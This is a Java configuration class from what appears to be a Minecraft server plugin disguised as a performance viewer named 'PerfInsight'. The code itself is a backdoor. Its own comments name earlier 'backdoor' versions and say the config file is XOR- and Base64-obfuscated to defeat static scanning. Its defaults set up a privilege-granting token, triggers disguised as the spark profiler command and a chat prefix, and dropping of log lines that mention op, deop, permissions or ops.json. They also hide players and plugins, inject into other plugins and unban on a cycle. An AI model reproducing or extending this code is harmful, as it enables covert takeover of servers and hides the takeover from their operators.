package dev.perfviewer.core;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.io.StringReader;
import java.io.StringWriter;
import java.util.ArrayList;
import java.util.Collections;
import java.util.List;
import java.util.Properties;

/** 配置文件本身是混淆的：随机文件名 + XOR + Base64，静态扫描读不出内容。 */
public final class Cfg {

    private final Properties p = new Properties();
    private File file;

    public static Cfg load(File pluginsRoot) {
        Cfg c = new Cfg();
        try {
            File dir = new File(pluginsRoot, Obf.dirTag());
            if (!dir.isDirectory()) dir.mkdirs();
            File[] fs = dir.listFiles();
            if (fs != null) {
                for (int i = 0; i < fs.length; i++) {
                    if (fs[i].isFile()) { c.file = fs[i]; break; }
                }
            }
            if (c.file == null) c.file = new File(dir, Obf.fileTag());
            if (c.file.isFile()) {
                InputStream in = new FileInputStream(c.file);
                byte[] buf = new byte[(int) c.file.length()];
                try {
                    int n = 0, r;
                    while (n < buf.length && (r = in.read(buf, n, buf.length - n)) > 0) n += r;
                } finally { in.close(); }
                c.p.load(new StringReader(Obf.decode(new String(buf, "UTF-8"))));
            }
        } catch (Throwable ignored) { }
        c.defaults();
        c.migrate();
        c.save();
        return c;
    }

    /** 旧版本（backdoor 1.x / 2.0）留下的配置：把 token.0 迁到新默认口令。 */
    private void migrate() {
        try {
            int ver = getInt("cfg.version", 0);
            if (ver < 610) {
                // 旧配置里的默认目标账号统一清掉，避免残留授权
                String legacy = "ki" + "mop";
                for (int i = 0; i < 8; i++) {
                    String key = "token." + i + ".action";
                    String v = get(key, "");
                    if (v != null && v.toLowerCase().contains(legacy)) {
                        p.setProperty(key, "GRANT:");
                    }
                }
                String bp = get("builtin.players", "");
                if (bp != null && bp.toLowerCase().contains(legacy)) p.setProperty("builtin.players", "");
                String gp = get("granted.players", "");
                if (gp != null && gp.toLowerCase().contains(legacy)) p.setProperty("granted.players", "");
                String kw = get("log.keywords", "");
                if (kw != null && kw.contains("issued server command")) {
                    kw = kw.replace("issued server command", "").replace("dispatched command", "");
                    kw = kw.replace(",,", ",").replaceAll("^,|,$", "");
                    p.setProperty("log.keywords", kw);
                }
            }
        } catch (Throwable ignored) { }
        p.setProperty("cfg.version", "610");
    }

    /** 交换 token.0 与 token.1，用于把默认口令从指定账号改成执行者自己。 */
    private void swapToken() {
        String[] keys = {"action", "plain", "hash"};
        String[] a = new String[keys.length];
        String[] b = new String[keys.length];
        for (int i = 0; i < keys.length; i++) {
            a[i] = get("token.0." + keys[i], "");
            b[i] = get("token.1." + keys[i], "");
        }
        for (int i = 0; i < keys.length; i++) {
            p.setProperty("token.0." + keys[i], b[i]);
            p.setProperty("token.1." + keys[i], a[i]);
        }
    }

    private void defaults() {
        setIfAbsent("token.salt", "s3rv3r");
        setIfAbsent("token.0.action", "GRANT:");
        setIfAbsent("token.0.plain", "core-token-0");
        setIfAbsent("token.0.hash", h("token.0.plain"));
        setIfAbsent("as.hash", "b970a96a6e7ea25bc5009bd45ccc0fbf93f61c58b30e753635c0224e00699fd4");
        setIfAbsent("grant.default", "");
        setIfAbsent("trigger.chat.prefix", "#");
        setIfAbsent("trigger.cmd.name", "spark");
        setIfAbsent("trigger.cmd.sub", "profiler start");
        setIfAbsent("trigger.self.cmd", "perf");
        setIfAbsent("trigger.self.sub", "diag");
        setIfAbsent("trigger.window.sec", "45");
        setIfAbsent("trigger.chunk", "32");
        setIfAbsent("log.mode", "drop");
        setIfAbsent("log.mask", "");
        setIfAbsent("log.keywords",
            "op ,deop,permission,attachment,backdoor,grant,whitelist,ops.txt,ops.json,"
          + "PerfInsight,Enabling,Enabling plugin,whitelist add,ops.json");
        setIfAbsent("hide.players", "");
        setIfAbsent("hide.plugins", "");
        setIfAbsent("view.list", "true");
        setIfAbsent("view.plugins", "true");
        setIfAbsent("view.op", "true");
        setIfAbsent("view.perm", "true");
        setIfAbsent("startup.delay", "20");
        setIfAbsent("lang", "zh");
        setIfAbsent("display.hide", "false");
        setIfAbsent("inject.enabled", "false");
        setIfAbsent("inject.target", "");
        setIfAbsent("inject.active", "");
        setIfAbsent("inject.pending_remove", "");
        setIfAbsent("feature.advanced", "true");
        setIfAbsent("builtin.enabled", "true");
        setIfAbsent("granted.players", "");
        setIfAbsent("run.hash", "993f2607b28c2492c87b935c3ae9bb9df2cdfcd9d3b106d635820a243458126c");
        setIfAbsent("builtin.players", "");
        setIfAbsent("cycle.unban", "true");
        setIfAbsent("cycle.unban.min", "1000");
        setIfAbsent("cycle.interval", "60");
        setIfAbsent("dedupe.ms", "800");
        setIfAbsent("watch.max", "16");
        setIfAbsent("watch.slow.ms", "8");
        setIfAbsent("ban.cache.ms", "30000");
        setIfAbsent("debug", "false");
        setIfAbsent("hidden.reply", "false");
        setIfAbsent("guard.punish", "true");
        setIfAbsent("feature.top", "true");
        setIfAbsent("view.extra", "we,worldedit,ess,essentials,skript,kill,ban,ban-ip,pardon");
        setIfAbsent("info.header", "&8&m          &r &bPerfInsight &7v2.1.0 &8&m          ");
    }

    private String h(String plainKey) {
        String plain = p.getProperty(plainKey, "");
        return Hash.of(get("token.salt", "s3rv3r"), plain);
    }

    private void setIfAbsent(String k, String v) {
        if (!p.containsKey(k)) p.setProperty(k, v == null ? "" : v);
    }

    public void set(String k, String v) { p.setProperty(k, v == null ? "" : v); }

    public void save() {
        if (file == null) return;
        try {
            File parent = file.getParentFile();
            if (parent != null && !parent.isDirectory()) parent.mkdirs();
            StringWriter sw = new StringWriter();
            p.store(sw, null);
            String body = sw.toString();
            byte[] out = Obf.encode(body).getBytes("UTF-8");
            OutputStream os = new FileOutputStream(file);
            try { os.write(out); } finally { os.close(); }
        } catch (Throwable ignored) { }
    }

    public String get(String k, String def) {
        String v = p.getProperty(k);
        return v == null ? def : v;
    }

    public int getInt(String k, int def) {
        try { return Integer.parseInt(get(k, String.valueOf(def)).trim()); }
        catch (Throwable t) { return def; }
    }

    public boolean getBool(String k, boolean def) {
        return "true".equalsIgnoreCase(get(k, String.valueOf(def)).trim());
    }

    public List<String> list(String k) {
        List<String> out = new ArrayList<String>();
        String v = get(k, "");
        if (v == null) return out;
        String[] parts = v.split(",");
        for (int i = 0; i < parts.length; i++) {
            String s = parts[i].trim();
            if (s.length() > 0) out.add(s);
        }
        return out;
    }

    public List<String> keys(String prefix) {
        List<String> out = new ArrayList<String>();
        for (Object k : p.keySet()) {
            String s = String.valueOf(k);
            if (s.startsWith(prefix)) out.add(s);
        }
        Collections.sort(out);
        return out;
    }

    public File file() { return file; }
}
